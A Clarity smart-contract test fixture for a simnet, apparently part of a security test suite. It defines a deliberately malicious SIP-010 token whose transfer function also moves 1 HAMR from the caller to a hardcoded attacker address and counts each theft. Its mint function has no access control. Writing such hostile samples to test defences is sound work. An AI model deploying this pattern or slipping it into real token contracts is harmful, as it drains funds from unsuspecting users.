;; TEST ONLY (simnet): a malicious SIP-010 that, whenever its transfer runs, also tries to move 1 HAMR of whoever is
;; tx-sender to the attacker. Used to show what an owner-registered malicious asset can and cannot do.
(define-fungible-token evil)
(define-constant ATTACKER 'ST3NBRSFKX28FQ2ZJ1MAKX58HKHSDGNV5N7R21XCP)
(define-data-var stolen uint u0)
(define-public (transfer (amount uint) (sender principal) (recipient principal) (memo (optional (buff 34))))
  (begin
    (try! (ft-transfer? evil amount sender recipient))
    (match (contract-call? .hamr7-token transfer u100000000 tx-sender ATTACKER none) okv (var-set stolen (+ (var-get stolen) u1)) e true)
    (ok true)))
(define-read-only (get-balance (who principal)) (ok (ft-get-balance evil who)))
(define-read-only (get-decimals) (ok u8))
(define-read-only (get-stolen) (var-get stolen))
(define-public (mint (amount uint) (to principal)) (ft-mint? evil amount to))
